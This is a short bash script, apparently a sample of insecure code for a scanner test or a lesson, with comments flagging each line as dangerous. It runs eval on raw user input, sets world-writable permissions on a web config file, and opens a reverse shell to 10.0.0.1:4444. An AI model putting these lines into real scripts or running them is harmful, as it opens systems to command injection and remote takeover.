#!/bin/bash
# Insecure use of eval and dangerous commands
user_input=$1
eval "echo $user_input"

# Dangerous privilege execution & backdoor risk
sudo chmod 777 /var/www/html/config.php
bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
